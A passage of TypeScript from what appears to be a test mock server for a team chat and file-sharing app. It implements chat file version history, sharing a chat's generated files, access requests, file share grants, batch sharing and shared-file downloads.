    const out = (v: { id: string; version: number; data: Uint8Array; by: string; byName: string; at: string; ai?: true }, head: boolean, a: Attachment) =>
      ({ id: v.id, version: v.version, name: a.name, size: v.data.byteLength, mime: a.mime, createdAt: v.at, by: v.by, byName: v.byName, ...(v.ai ? { ai: true as const } : {}), ...(head ? { head: true as const } : {}) })
    const canEdit = (chatId: string, a: Attachment) => TEXT.test(a.name) && !this.chatFileProject.has(chatId) && !this.chats.find((x) => x.id === chatId)?.deletedAt
    const put = (chatId: string, fileId: string, data: Uint8Array, who: { id: string; name: string }, ai?: true) => {
      const { a, chain } = chainOf(chatId, fileId, who.id)
      const head = chain[chain.length - 1]!
      const v = { id: uuidv7(), version: head.version + 1, data, by: who.id, byName: who.name, at: now(), ...(ai ? { ai } : {}) }
      chain.push(v)
      // the root and the newest 19 (CHAT_FILE_VERSIONS_KEPT)
      while (chain.length > 20) chain.splice(1, 1)
      const updated = { by: v.by, byName: v.byName, at: v.at, version: v.version, ...(ai ? { ai } : {}) }
      for (const m of carriers(fileId)) {
        m.attachments = m.attachments.map((x) => (x.id === fileId ? { ...x, size: data.byteLength, updated } : x))
        const ev = { type: 'message.attachments' as const, data: { chatId, messageId: m.id, attachments: m.attachments.map((x) => (({ fromSha256: _s, ...rest }) => rest)(x as Attachment & { fromSha256?: string })) } }
        // to everyone in the chat but whom the file is hidden from (chat/chat-file-edit.ts tellChat)
        if (this.peopleShared.has(chatId)) { const aud = this.peopleAudience(chatId); this.sharedSend((uid) => (aud.includes(uid) && !this.chatFileHidden.get(fileId)?.has(uid) ? ev : null)) }
        else this.publish(ev)
      }
      return { a, chain, v, head }
    }
    h.chatFileVersions = (c) => {
      const { a, chain } = chainOf(c.params.id!, c.params.fileId!, c.user.id)
      return { items: chain.map((v, i) => out(v, i === chain.length - 1, a)), canEdit: canEdit(c.params.id!, a) }
    }
    h.saveChatFile = (c) => {
      const { a } = chainOf(c.params.id!, c.params.fileId!, c.user.id)
      if (!canEdit(c.params.id!, a)) fail('conflict', 409, "This file can't be edited here. Download it to edit it.", undefined, { reason: 'chat_file_read_only' })
      const r = put(c.params.id!, c.params.fileId!, new TextEncoder().encode(String(c.body.content)), c.user)
      return { version: out(r.v, true, r.a), beside: !!c.body.baseVersion && c.body.baseVersion !== r.head.id }
    }
    h.restoreChatFileVersion = (c) => {
      const { a, chain } = chainOf(c.params.id!, c.params.fileId!, c.user.id)
      if (!canEdit(c.params.id!, a)) fail('conflict', 409, "This file can't be edited here. Download it to edit it.", undefined, { reason: 'chat_file_read_only' })
      const old = chain.find((v) => v.version === Number(c.params.version)) ?? fail('not_found', 404)
      const r = put(c.params.id!, c.params.fileId!, old.data, c.user)
      return { version: out(r.v, true, r.a), beside: false }
    }
    const baseFile = h.chatFile!
    h.chatFile = (c) => {
      if (this.chatFileHidden.get(c.params.fileId!)?.has(c.user.id)) fail('not_found', 404)
      const chain = this.chatFileChains.get(c.params.fileId!)
      if (!chain || c.query.thumb) return baseFile(c)
      const { a } = chainOf(c.params.id!, c.params.fileId!, c.user.id)
      const v = c.query.version ? chain.find((x) => x.version === Number(c.query.version)) ?? fail('not_found', 404) : chain[chain.length - 1]!
      return new Response(v.data as unknown as BodyInit, { headers: { 'content-type': a.mime, 'content-disposition': c.query.download ? 'attachment' : 'inline' } })
    }
    // a file carried only by answers hidden from the viewer: left out of their messages (the server's attachmentsOf)
    const baseList = h.listMessages!
    h.listMessages = async (c) => {
      const r = (await baseList(c)) as { items: Message[] }
      if (!this.chatFileHidden.size) return r
      return { ...r, items: r.items.map((m) => ({ ...m, attachments: m.attachments.filter((a) => !this.chatFileHidden.get(a.id)?.has(c.user.id)) })) }
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => { this.chatFileChains = new Map(); this.chatFileHidden = new Map(); this.chatFileProject = new Set(); baseReset(o) }
    const baseControl = this.testControl.bind(this)
    this.testControl = async (p, req) => {
      if (p === '/__test/chat-file-hidden') {
        const b = (await req.json()) as { fileId: string; from: string }
        this.chatFileHidden.set(b.fileId, new Set([...(this.chatFileHidden.get(b.fileId) ?? []), b.from]))
        return Response.json({ ok: true })
      }
      if (p === '/__test/chat-file-project') {
        this.chatFileProject.add(((await req.json()) as { chatId: string }).chatId)
        return Response.json({ ok: true })
      }
      if (p === '/__test/chat-file-version') {
        const b = (await req.json()) as { chatId: string; fileId: string; content: string; by: string; ai?: true }
        const u = this.users.find((x) => x.id === b.by) ?? fail('not_found', 404)
        put(b.chatId, b.fileId, new TextEncoder().encode(b.content), u, b.ai)
        return Response.json({ ok: true })
      }
      return baseControl(p, req)
    }
  }
  private installShareChatFiles() {
    const h = this.handlers
    const ownerOf = (chatId: string) => this.sharedChats.get(chatId)?.by.id ?? this.chatOwners.get(chatId) ?? null
    const copies = (chatId: string) => this.messages.filter((m) => m.chatId === chatId && m.role === 'assistant').flatMap((m) => m.attachments.filter((a) => a.origin === 'shared-copy') as (Attachment & { fromSha256?: string })[])
    const pending = (chatId: string) => (this.chatMade.get(chatId)?.files ?? []).filter((f) => this.files.has(f.path) && !copies(chatId).some((a) => a.from === f.path && a.fromSha256 === sha(f)))
    const sha = (f: { path: string; v: number }) => (f.v.toString(16) + '0'.repeat(64)).slice(0, 64)
    const out = (fs: { path: string }[]) => fs.map((f) => ({ name: f.path.slice(f.path.lastIndexOf('/') + 1), place: ['내 파일', ...f.path.split('/').slice(2, -1)].join(' › '), size: this.files.get(f.path)?.data?.byteLength ?? 0 }))
    const filesKey = (chatId: string) => `files:${pending(chatId).map((f) => `${f.path}@${f.v}`).join('|')}`
    const copyAll = (chatId: string, list: { path: string; v: number }[]) => {
      const made = this.chatMade.get(chatId)
      const m = this.messages.find((x) => x.id === made?.answerId)
      if (!m) return 0
      for (const f of list) {
        const n = this.files.get(f.path)!
        const name = f.path.slice(f.path.lastIndexOf('/') + 1)
        const mime = mimeOf(name) ?? 'application/octet-stream'
        const a: Attachment & { data: Uint8Array } = { id: uuidv7(), name, path: '', size: n.data!.byteLength, mime, kind: /\.pdf$/i.test(name) ? 'pdf' : /\.(html?|md|txt)$/i.test(name) ? 'text' : 'other', source: 'chat', origin: 'shared-copy', from: f.path, fromSha256: sha(f), data: n.data! } as Attachment & { fromSha256: string; data: Uint8Array }
        this.attachments.set(a.id, a)
        const { data: _d, ...shown } = a
        m.attachments = [...m.attachments, shown]
      }
      this.publish({ type: 'chat.updated', data: { chatId, change: 'updated', chat: this.chats.find((x) => x.id === chatId)! } })
      return list.length
    }
    const baseControl = this.testControl.bind(this)
    this.testControl = async (p, req) => {
      if (p !== '/__test/chat-made') return baseControl(p, req)
      const body = (await req.json().catch(() => ({}))) as { chatId: string; files?: { path: string; content: string }[]; change?: string; link?: boolean }
      const answer = this.messages.find((m) => m.chatId === body.chatId && m.role === 'assistant')
      if (!answer) return Response.json({ ok: false }, { status: 404 })
      const rec = this.chatMade.get(body.chatId) ?? { answerId: answer.id, files: [] }
      for (const f of body.files ?? []) {
        this.putFile(f.path, /\.pdf$/i.test(f.path) ? makePdf([f.content]) : f.content)
        rec.files.push({ path: f.path, v: 1 })
      }
      if (body.change) { const f = rec.files.find((x) => x.path === body.change); if (f) { f.v++; this.putFile(f.path, `changed ${f.v}`) } }
      this.chatMade.set(body.chatId, rec)
      if (body.link) answer.content = `견적서를 만들었어요.\n\n${rec.files.map((f) => `- [${f.path.slice(f.path.lastIndexOf('/') + 1)}](/files/view?path=${encodeURIComponent(f.path)})`).join('\n')}`
      return Response.json({ ok: true })
    }
    const over = (name: ApiName, fn: (c: Ctx, base: Handler) => unknown) => {
      const base = h[name]!
      h[name] = (c) => fn(c, base)
    }
    // a copy's source path only for the chat's creator (server/src/chat/store.ts copyForViewer); never its sha256
    over('listMessages', async (c, base) => {
      const r = (await base(c)) as { items: Message[] }
      const creator = ownerOf(c.params.id!) === c.user.id
      return { ...r, items: r.items.map((m) => ({ ...m, attachments: m.attachments.map((a) => (a.origin === 'shared-copy' ? (({ fromSha256: _s, from, ...rest }) => (creator ? { ...rest, from } : rest))(a as Attachment & { fromSha256?: string }) : a)) })) }
    })
    over('getChatAudience', async (c, base) => {
      const a = (await base(c)) as ChatAudience
      const left = pending(c.params.id!)
      // the Share dialog's one line: how many files the chat lists (docs/decisions/20261213-chat-files-follow-membership.md)
      const n = this.chatMade.get(c.params.id!)?.files.filter((f) => this.files.has(f.path)).length ?? 0
      const line = (a.kind === 'people' || a.kind === 'private') && a.canEdit && n ? { chatFiles: n } : {}
      // (an older app's copy step: madeFiles and its key)
      return (a.kind === 'people' || a.kind === 'private') && a.canEdit && left.length ? { ...a, ...line, madeFiles: out(left), madeFilesKey: filesKey(c.params.id!) } : { ...a, ...line }
    })
    // a file the chat lists opens, read only, for everyone it is shared with (server/src/chat/chat-file-grant.ts): the
    // file routes with `chat` read it as its creator when the caller's own access refuses it
    const viaChat = (c: Ctx): Ctx | null => {
      const chatId = c.query.chat
      const p = c.query.path
      if (!chatId || !p || !this.peopleShared.has(chatId) || !this.peopleAudience(chatId).includes(c.user.id)) return null
      if (!(this.chatMade.get(chatId)?.files ?? []).some((f) => f.path === p)) return null
      const owner = this.users.find((u) => u.id === ownerOf(chatId))
      return owner ? { ...c, user: owner } : null
    }
    for (const name of ['download', 'content', 'preview'] as const) {
      if (!h[name]) continue
      over(name, async (c, base) => {
        try { return await base(c) } catch (e) {
          const as = viaChat(c)
          if (!as) throw e
          const r = await base(as)
          return name === 'content' ? { ...(r as object), access: 'read' } : r
        }
      })
    }
    over('previewChatAudience', async (c, base) => {
      const r = (await base(c)) as { check: { added: number; madeFiles?: unknown }; previewKey: string }
      const left = ownerOf(c.params.id!) === c.user.id || !this.peopleShared.has(c.params.id!) ? pending(c.params.id!) : []
      return r.check.added && left.length ? { check: { ...r.check, madeFiles: out(left) }, previewKey: `${r.previewKey}#${filesKey(c.params.id!)}` } : r
    })
    over('putChatAudience', async (c, base) => {
      const chatId = c.params.id!
      const body = c.body as { subjects: { subjectType: string; subjectId: string }[]; confirmKey?: string; withFiles?: boolean }
      const [k, fk] = (body.confirmKey ?? '').split('#')
      const left = pending(chatId)
      const empty = { added: 0, memoryAnswers: 0, fileAnswers: 0, accountAnswers: 0, places: [], otherPlaces: false, roomsUnseen: false, unchecked: 0 }
      // the files: the key of the list the box showed (already shared: the files alone; adding people: with them)
      if (body.withFiles && !fk) {
        if (body.confirmKey !== filesKey(chatId)) return { status: 'confirm', check: { ...empty, ...(left.length ? { madeFiles: out(left) } : {}) }, confirmKey: filesKey(chatId), reason: body.confirmKey ? 'changed' : 'unchecked' }
        const r = (await base({ ...c, body: { subjects: body.subjects } } as Ctx)) as Record<string, unknown>
        const n = copyAll(chatId, left)
        return { ...r, ...(n ? { filesAdded: n } : {}) }
      }
      // adding people: the key carries the files' own part
      if (fk !== undefined && fk !== filesKey(chatId)) {
        const p = (await h.previewChatAudience!({ ...c, body: { subjects: body.subjects } } as Ctx)) as { check: unknown; previewKey: string }
        return { status: 'confirm', check: p.check, confirmKey: p.previewKey, reason: 'changed' }
      }
      // (a side chat's room mode passes through as it is: SideChatShareDialog)
      if ((c.body as { room?: boolean }).room !== undefined) return base(c)
      const r = (await base({ ...c, body: { subjects: body.subjects, ...(k ? { confirmKey: k } : {}) } } as Ctx)) as Record<string, unknown> & { status: string; confirmKey?: string; check?: Record<string, unknown> }
      if (r.status === 'confirm') return left.length ? { ...r, check: { ...r.check, madeFiles: out(left) }, confirmKey: `${r.confirmKey}#${filesKey(chatId)}` } : r
      const n = body.withFiles ? copyAll(chatId, left) : 0
      return { ...r, ...(n ? { filesAdded: n } : {}) }
    })
    // the panel (server/src/chat/access-requests.ts fileView / fileRequest)
    const rel = (p: string) => p.replace(/^\/+|\/+$/g, '')
    const askable = async (c: Ctx, p: string) => {
      await h.getChat!({ ...c, params: { id: c.params.id! } } as Ctx)
      const chatId = c.params.id!
      const owner = ownerOf(chatId)
      if (!this.peopleShared.has(chatId) || !owner || owner === c.user.id) return null
      const copy = [...copies(chatId)].reverse().find((a) => a.from === rel(p))
      if (copy) return { copy, owner, made: null }
      const made = pending(chatId).find((f) => f.path === rel(p))
      return made ? { copy: null, owner, made } : null
    }
    const waitingAsk = (chatId: string, p: string, u: string) => this.accessRequests.find((r) => r.kind === 'chat' && r.targetId === chatId && r.file?.path === p && r.userId === u && r.state === 'pending')
    // GET /api/files/moved (#334, components/FileMoved.tsx): the mock keeps no move history, so nothing is known: 'no'
    // (the panel then shows its usual line)
    h.moved = () => ({ status: 'no' })
    // GET/POST /api/rooms/:id/messages/:messageId/file-access (QA S-120, components/RoomFileAsk.tsx): the mock keeps no
    // file requests for room links, so nothing is offered ('no': the panel shows its usual line)
    h.roomFileAccess = () => ({ status: 'no' })
    h.requestRoomFile = () => fail('not_found', 404)
    h.chatFileAccess = async (c) => {
      const x = await askable(c, String(c.query.path ?? ''))
      if (!x) return { status: 'no' }
      if (x.copy) return { status: 'copy', fileId: x.copy.id, name: x.copy.name }
      const by = this.users.find((u) => u.id === x.owner)?.name ?? ''
      const name = x.made!.path.slice(x.made!.path.lastIndexOf('/') + 1)
      const w = waitingAsk(c.params.id!, x.made!.path, c.user.id)
      return w ? { status: 'asked', askedAt: w.at, by, name } : { status: 'ask', by, name }
    }
    h.requestChatFile = async (c) => {
      const x = (await askable(c, String((c.body as { path: string }).path))) ?? fail('not_found', 404)
      if (x.copy) return { status: 'open' }
      const w = waitingAsk(c.params.id!, x.made!.path, c.user.id)
      if (w) return { status: 'already', askedAt: w.at }
      const r = { id: uuidv7(), kind: 'chat' as const, targetId: c.params.id!, userId: c.user.id, note: null, at: now(), state: 'pending' as const, file: { path: x.made!.path, name: x.made!.path.slice(x.made!.path.lastIndexOf('/') + 1) } }
      this.accessRequests.push(r)
      this.note(x.owner, { kind: 'access_request', code: 'access.requested', requestId: r.id })
      return { status: 'sent', askedAt: r.at }
    }
    over('answerAccessRequest', async (c, base) => {
      const r = this.accessRequests.find((x) => x.id === c.params.id)
      if (!r?.file) return base(c)
      if (ownerOf(r.targetId) !== c.user.id) fail('not_found', 404)
      if (r.state !== 'pending') return { state: r.state }
      if ((c.body as { answer: string }).answer === 'decline') { r.state = 'declined'; this.note(r.userId, { kind: 'access_request', code: 'access.answered', requestId: r.id }); return { state: 'declined' } }
      const f = pending(r.targetId).find((x) => x.path === r.file!.path)
      if (!f) { r.state = 'closed'; return { state: 'closed' } }
      copyAll(r.targetId, [f])
      r.state = 'approved'
      this.note(r.userId, { kind: 'access_request', code: 'access.answered', requestId: r.id })
      return { state: 'approved' }
    })
    const baseItem = this.inboxItem.bind(this)
    this.inboxItem = (n) => {
      if (n.kind !== 'access_request') return baseItem(n)
      const r = this.accessRequests.find((x) => x.id === n.requestId)
      if (!r?.file) return baseItem(n)
      const base = { id: n.id, eventType: n.code, sourceId: n.id, code: n.code, createdAt: n.createdAt, readAt: n.readAt, chatId: null }
      const title = this.chats.find((x) => x.id === r.targetId)?.title ?? null
      if (n.code === 'access.answered') {
        if (r.state !== 'approved') return { ...base, link: null, accessRequest: { kind: null, by: null, name: null, targetId: null, state: 'declined' as const } }
        return { ...base, chatId: r.targetId, link: 'chat' as const, accessRequest: { kind: 'chat' as const, by: null, name: title, targetId: r.targetId, state: 'approved' as const, file: { name: r.file.name } } }
      }
      const may = ownerOf(r.targetId) === n.userId
      return { ...base, link: null, accessRequest: { kind: 'chat' as const, by: this.users.find((u) => u.id === r.userId)?.name ?? null, name: title, targetId: r.targetId, file: { name: r.file.name }, requestId: r.id, state: r.state, ...(may && r.state === 'pending' ? { canAnswer: true as const } : {}) } }
    }
    const baseReset = this.reset.bind(this)
    this.reset = (o) => { this.chatMade = new Map(); baseReset(o) }
  }
  private installLinkNames() {
    const h = this.handlers
    const ctxOf = (u: User, params: Record<string, string>, query: Record<string, string> = {}): Ctx => ({ user: u, params, query, body: undefined, req: new Request('http://mock.local/') })
    h.linkNames = async (c) => {
      const links = (c.body as { links: { kind: string; id: string }[] }).links
      const seen = new Set<string>()
      const items: { kind: string; id: string; name: string | null; folder?: true; room?: unknown }[] = []
      for (const l of links) {
        const key = `${l.kind}:${l.id}`
        if (seen.has(key)) continue
        seen.add(key)
        let named: { name: string | null; folder?: true; room?: unknown } = { name: null }
        try {
          if (l.kind === 'chat') named = { name: ((await h.getChat!(ctxOf(c.user, { id: l.id }))) as { title: string }).title }
          else if (l.kind === 'project') named = { name: ((await h.getProject!(ctxOf(c.user, { id: l.id }))) as { name: string }).name }
          else if (l.kind === 'room') {
            const r = (await h.getRoom!(ctxOf(c.user, { id: l.id }))) as { kind: string; name: string | null; peers: unknown[]; memberCount: number }
            named = { name: r.name ?? '', room: { kind: r.kind, name: r.name, peers: r.peers, memberCount: r.memberCount } }
          } else if (l.kind === 'share' && c.user.role !== 'guest') {
            const v = (await h.sharedFile!(ctxOf(c.user, { id: l.id }))) as { status: string; name?: string; kind?: string }
            if (v.status === 'open') named = { name: v.name ?? null, ...(v.kind === 'folder' ? { folder: true as const } : {}) }
          } else if ((l.kind === 'file' || l.kind === 'folder') && this.files.has(l.id) && this.access(l.id, c.user) !== 'none') {
            named = { name: l.id.slice(l.id.lastIndexOf('/') + 1) }
          }
        } catch { named = { name: null } }
        items.push({ kind: l.kind, id: l.id, ...named })
      }
      return { items }
    }
  }

  fileOwner(path: string): string | null {
    if (path.startsWith('users/')) return path.split('/')[1] ?? null
    return this.fileCreators.get(path) ?? null
  }
  fileLinkOf(path: string): string {
    for (const [id, p] of this.fileLinks) if (p === path) return id
    const id = crypto.randomUUID().replace(/-/g, '').slice(0, 22)
    this.fileLinks.set(id, path)
    return id
  }
  grantedFile(path: string, u: User): boolean {
    // "Everyone on the team" (FILE_SHARE_EVERYONE): every active member, never a guest
    return (this.fileGrants.get(path) ?? []).some((x) => (x.subjectType === 'user' ? x.subjectId === u.id : x.subjectId === FILE_SHARE_EVERYONE ? u.role !== 'guest' && u.status === 'active' : u.groupIds.includes(x.subjectId)))
  }
  /** one Share press of several files (files/shares.ts shareMany): its files by path, and who pressed */
  fileBatches = new Map<string, { byId: string; paths: string[] }>()
  canShareFile(path: string, u: User): boolean {
    if (u.role === 'guest' || this.access(path, u) !== 'write') return false
    const owner = this.fileOwner(path)
    if (owner === u.id) return u.role !== 'member' || this.settings.memberFileShares
    return !path.startsWith('users/') && u.role !== 'member'
  }
  fileSharesView(path: string, u: User) {
    const ownerId = this.fileOwner(path)
    const owner = ownerId ? this.users.find((x) => x.id === ownerId) : undefined
    const canShare = this.canShareFile(path, u)
    // taking people off: whoever may share, and the file's owner always (files/shares.ts shareRight `stop`)
    const canStop = canShare || (u.role !== 'guest' && ownerId === u.id)
    const rows = (this.fileGrants.get(path) ?? []).flatMap((x): FileShareRow[] => {
      const lvl = x.edit ? { edit: true as const } : {}
      if (x.subjectType === 'group' && x.subjectId === FILE_SHARE_EVERYONE) return [{ subjectType: 'group' as const, subjectId: FILE_SHARE_EVERYONE, name: (u.localeChoice ?? this.settings.defaultLocale) === 'ko' ? '\ud300 \uc804\uccb4' : 'Everyone on the team', everyone: true as const, ...lvl }]
      if (x.subjectType === 'group') { const g = this.groups.find((y) => y.id === x.subjectId); return g ? [{ subjectType: 'group' as const, subjectId: g.id, name: g.name, ...lvl }] : [] }
      const p = this.users.find((y) => y.id === x.subjectId)
      return p ? [{ subjectType: 'user' as const, subjectId: p.id, name: p.name, ...(p.status !== 'active' ? { inactive: true as const } : {}), ...lvl }] : []
    })
    const art = this.artifactDocs.find((d) => d.path === path)
    const linkId = [...this.fileLinks].find(([, p]) => p === path)?.[0]
    return {
      path, link: linkId ? { id: linkId, url: fileLinkUrl(linkId) } : null, canShare, canStop,
      owner: owner ? { id: owner.id, name: owner.name } : null, mine: ownerId === u.id, teamFile: !path.startsWith('users/'),
      ...(u.role === 'member' && ownerId === u.id && !this.settings.memberFileShares ? { off: true as const } : {}),
      people: canShare || this.grantedFile(path, u) || ownerId === u.id ? rows : [],
      ...(art ? { artifact: { id: art.id } } : {}),
    }
  }
  /** an edit grant reaching `u` on the file at `path` (files/shares.ts: an artifact's file only) */
  editGrant(path: string, u: User): boolean {
    return u.role !== 'guest' && (this.fileGrants.get(path) ?? []).some((x) => x.edit && (x.subjectType === 'user' ? x.subjectId === u.id : x.subjectId === FILE_SHARE_EVERYONE ? u.status === 'active' : u.groupIds.includes(x.subjectId)))
  }

  private installFileShares() {
    const h = this.handlers
    const fileAt = (path: string) => { const n = this.files.get(path); if (!n || n.type !== 'file') fail('not_found', 404); return n! }
    const opens = (path: string, u: User) => u.role !== 'guest' && (this.access(path, u) !== 'none' || this.grantedFile(path, u))
    h.fileLink = (c) => {
      const path: string = c.body.path
      const n = this.files.get(path)
      if (!n || this.access(path, c.user) === 'none') fail('not_found', 404)
      if (n!.type === 'folder') fail('validation', 400, undefined, undefined, { reason: 'is_folder' })
      const id = this.fileLinkOf(path)
      return { id, url: fileLinkUrl(id) }
    }
    h.fileShares = (c) => {
      const path = c.query.path!
      fileAt(path)
      if (this.access(path, c.user) === 'none') fail('not_found', 404)
      return this.fileSharesView(path, c.user)
    }
    h.putFileShares = (c) => {
      const path: string = c.body.path
      fileAt(path)
      if (this.access(path, c.user) === 'none') fail('not_found', 404)
      // (a call that only takes people off passes for the file's owner: files/shares.ts)
      const stopOnly = !(c.body.add as unknown[]).length && this.fileOwner(path) === c.user.id && c.user.role !== 'guest'
      if (!this.canShareFile(path, c.user) && !stopOnly) {
        if (this.fileOwner(path) === c.user.id && !this.settings.memberFileShares) fail('forbidden', 403, 'Your team turned off sharing files for members.', undefined, { reason: 'file_shares_off' })
        fail('forbidden', 403, 'Only the owner can share this file.', undefined, { reason: 'file_share_not_owner' })
      }
      const list = [...(this.fileGrants.get(path) ?? [])]
      const key = (x: { subjectType: string; subjectId: string }) => `${x.subjectType}:${x.subjectId}`
      // the edit level: an artifact's file only (files/shares.ts change)
      const art = this.artifactDocs.some((d) => d.path === path)
      const levels = (c.body.levels ?? []) as { subjectType: string; subjectId: string; edit: boolean }[]
      if (!art && (levels.length || (c.body.add as { edit?: boolean }[]).some((x) => x.edit))) fail('validation', 400, 'Only an artifact can be shared with edit access. Other files are shared to view.', undefined, { reason: 'edit_artifact_only' })
      for (const l of levels) { const i = list.findIndex((y) => key(y) === key(l)); if (i >= 0) list[i] = { ...list[i]!, edit: l.edit } }
      for (const x of c.body.add as { subjectType: 'user' | 'group'; subjectId: string; edit?: boolean }[]) {
        const u = x.subjectType === 'user' ? this.users.find((y) => y.id === x.subjectId) : null
        if (x.subjectType === 'user' && (!u || u.role === 'guest')) fail('validation', 400, undefined, undefined, { reason: 'unknown_subject' })
        if (list.some((y) => key(y) === key(x))) continue
        list.push({ subjectType: x.subjectType, subjectId: x.subjectId, ...(art && x.edit ? { edit: true } : {}) })
        this.fileGrantMeta.set(`${path}\u0000${key(x)}`, { by: c.user.id, at: now() })
        const to = x.subjectType === 'user' ? [x.subjectId] : x.subjectId === FILE_SHARE_EVERYONE ? this.users.filter((y) => y.role !== 'guest' && y.status === 'active').map((y) => y.id) : this.groups.find((g) => g.id === x.subjectId)?.memberIds ?? []
        for (const id of to) if (id !== c.user.id) { if (c.quiet) c.quiet.add(id); else this.note(id, { kind: 'file_share', code: 'file.shared', byId: c.user.id, path, linkId: this.fileLinkOf(path) }) }
      }
      const out = new Set((c.body.remove as { subjectType: string; subjectId: string }[]).map(key))
      this.fileGrants.set(path, list.filter((x) => !out.has(key(x))))
      if (list.length) this.fileLinkOf(path)
      return this.fileSharesView(path, c.user)
    }
    // an AI share card's files as the caller may see them now (files/shares.ts cards): by link id; `gone` for anything
    // the folder rules do not let them read
    h.shareCards = (c) => ({
      items: [...new Set(c.body.ids as string[])].map((id) => {
        const path = this.fileLinks.get(id)
        if (!path || !this.files.has(path) || this.access(path, c.user) === 'none') return { id, gone: true as const }
        const v = this.fileSharesView(path, c.user)
        if (!v.canShare && !v.canStop) return { id, gone: true as const }
        return { id, path, name: path.slice(path.lastIndexOf('/') + 1), canShare: v.canShare, canStop: v.canStop, people: v.people }
      }),
    })
    // a share step's record (Step.shared) and the names in its label are its runner's alone (chat/store.ts viewSteps)
    const baseList = h.listMessages
    h.listMessages = (c) => {
      const out = baseList!(c) as { items: Message[] }
      return { ...out, items: out.items.map((m) => (m.steps?.some((s) => s.shared) ? { ...m, steps: m.steps.map((s) => { if (!s.shared || this.sharedBy.get(`${m.id}:${s.id}`) === c.user.id) return s; const { shared: _sh, detail: _d, ...rest } = s; return { ...rest, label: s.label.split(' · ')[0]! } }) } : m)) }
    }
    // several files in one press (files/shares.ts shareMany): each as the PUT's add, refusals listed; one notice per person
    h.shareFilesBatch = (c) => {
      const add = c.body.add as { subjectType: 'user' | 'group'; subjectId: string }[]
      const out = { shared: [] as string[], failed: [] as { path: string; message: string; reason?: string }[] }
      const got = new Map<string, string[]>()
      for (const path of c.body.paths as string[]) {
        const quiet = new Set<string>()
        try {
          h.putFileShares!({ ...c, body: { path, add, remove: [] }, quiet } as never)
          out.shared.push(path)
          for (const id of quiet) got.set(id, [...(got.get(id) ?? []), path])
        } catch (e) {
          if (!(e instanceof Fail)) throw e
          const reason = e.params?.reason
          out.failed.push({ path, message: e.message, ...(typeof reason === 'string' ? { reason } : {}) })
        }
      }
      let batch: string | null = null
      for (const [id, paths] of got) {
        if (paths.length === 1) { this.note(id, { kind: 'file_share', code: 'file.shared', byId: c.user.id, path: paths[0], linkId: this.fileLinkOf(paths[0]!) }); continue }
        if (!batch) { batch = crypto.randomUUID().replace(/-/g, '').slice(0, 22); this.fileBatches.set(batch, { byId: c.user.id, paths: out.shared }) }
        this.note(id, { kind: 'file_share', code: 'file.shared', byId: c.user.id, batchId: batch })
      }
      return out
    }
    h.sharedBatch = (c) => {
      const b = this.fileBatches.get(c.params.id!)
      const told = this.inbox.some((n) => n.userId === c.user.id && (n as { batchId?: string }).batchId === c.params.id)
      if (!b || !told) fail('not_found', 404)
      const files = b!.paths.filter((p) => this.files.has(p) && opens(p, c.user)).map((p) => ({ linkId: this.fileLinkOf(p), name: p.slice(p.lastIndexOf('/') + 1), size: this.files.get(p)!.data?.byteLength ?? 0 }))
      return { by: this.users.find((u) => u.id === b!.byId)?.name ?? null, files }
    }
    // who shared it with `u` (files/shares.ts sharerFor): their grant by name when there is one, else (only when the
    // folder does not let them read the file) the newest group or whole-team grant; null: none. `named`: by name.
    const sharerOf = (path: string, u: User): { name: string | null; at: string; named: boolean } | null => {
      const readable = this.access(path, u) !== 'none'
      const reaching = (this.fileGrants.get(path) ?? []).filter((x) => (x.subjectType === 'user' ? x.subjectId === u.id : !readable && (x.subjectId === FILE_SHARE_EVERYONE ? u.role !== 'guest' && u.status === 'active' : u.groupIds.includes(x.subjectId))))
      if (!reaching.length) return null
      const named = reaching.filter((x) => x.subjectType === 'user')
      const metas = (named.length ? named : reaching).map((x) => this.fileGrantMeta.get(`${path}\u0000${x.subjectType}:${x.subjectId}`) ?? { by: this.fileOwner(path) ?? '', at: '2026-11-01T09:00:00.000Z' })
      const newest = metas.sort((a, b) => b.at.localeCompare(a.at))[0]!
      return { name: this.users.find((x) => x.id === newest.by)?.name ?? null, at: newest.at, named: named.length > 0 }
    }
    // Files › Shared with me (files/shares.ts sharedWithMe, short): a file a grant gives me, not mine; a file the folder
    // lets me read only when the grant is by name; the qualifying grant names who and when; the files shared by name
    // first, then the group ones, each newest first; one page
    h.sharedWithMe = (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const items: { linkId: string; name: string; sharedBy: string | null; sharedAt: string; named: boolean }[] = []
      for (const path of this.fileGrants.keys()) {
        if (!this.files.has(path) || this.fileOwner(path) === c.user.id) continue
        const by = sharerOf(path, c.user)
        if (by) items.push({ linkId: this.fileLinkOf(path), name: path.slice(path.lastIndexOf('/') + 1), sharedBy: by.name, sharedAt: by.at, named: by.named })
      }
      items.sort((a, b) => Number(b.named) - Number(a.named) || b.sharedAt.localeCompare(a.sharedAt) || b.linkId.localeCompare(a.linkId))
      return { items: items.slice(0, 50).map(({ named: _, ...i }) => i), next: null }
    }
    h.sharedFile = (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const path = this.fileLinks.get(c.params.id!)
      if (!path || !this.files.has(path)) return { status: 'unknown' }
      if (opens(path, c.user)) {
        // opening it marks my "shared with you" notice of it read (files/shares.ts page)
        for (const x of this.inbox) if (x.userId === c.user.id && x.kind === 'file_share' && x.code === 'file.shared' && x.linkId === c.params.id && !x.readAt) x.readAt = now()
        const n = this.files.get(path)!
        const ownerId = this.fileOwner(path)
        const by = ownerId === c.user.id ? null : sharerOf(path, c.user)?.name ?? null
        return { status: 'open', name: path.slice(path.lastIndexOf('/') + 1), size: n.data?.byteLength ?? 0, mime: mimeOf(path) ?? null, sharedBy: by, mine: ownerId === c.user.id }
      }
      const waiting = this.fileRequests.find((r) => r.path === path && r.userId === c.user.id && r.state === 'pending')
      const ownerId = this.fileOwner(path)
      const owner = ownerId ? this.users.find((u) => u.id === ownerId) : undefined
      const canAsk = !(owner?.role === 'member' && !this.settings.memberFileShares)
      return { status: 'no_access', canAsk, askedAt: waiting?.at ?? null }
    }
    h.sharedFileDownload = (c) => {
      const path = this.fileLinks.get(c.params.id!)
      if (!path || !this.files.has(path) || !opens(path, c.user)) fail('not_found', 404)
      const n = fileAt(path!)
      const name = path!.slice(path!.lastIndexOf('/') + 1)
      return new Response(n.data! as unknown as BodyInit, { headers: { 'content-type': mimeOf(path!) ?? 'application/octet-stream', 'content-length': String(n.data!.byteLength), 'content-disposition': `${c.query.disposition === 'inline' ? 'inline' : 'attachment'}; filename*=UTF-8''${encodeURIComponent(name)}`, 'x-content-type-options': 'nosniff', 'content-security-policy': "sandbox; default-src 'none'" } })
    }
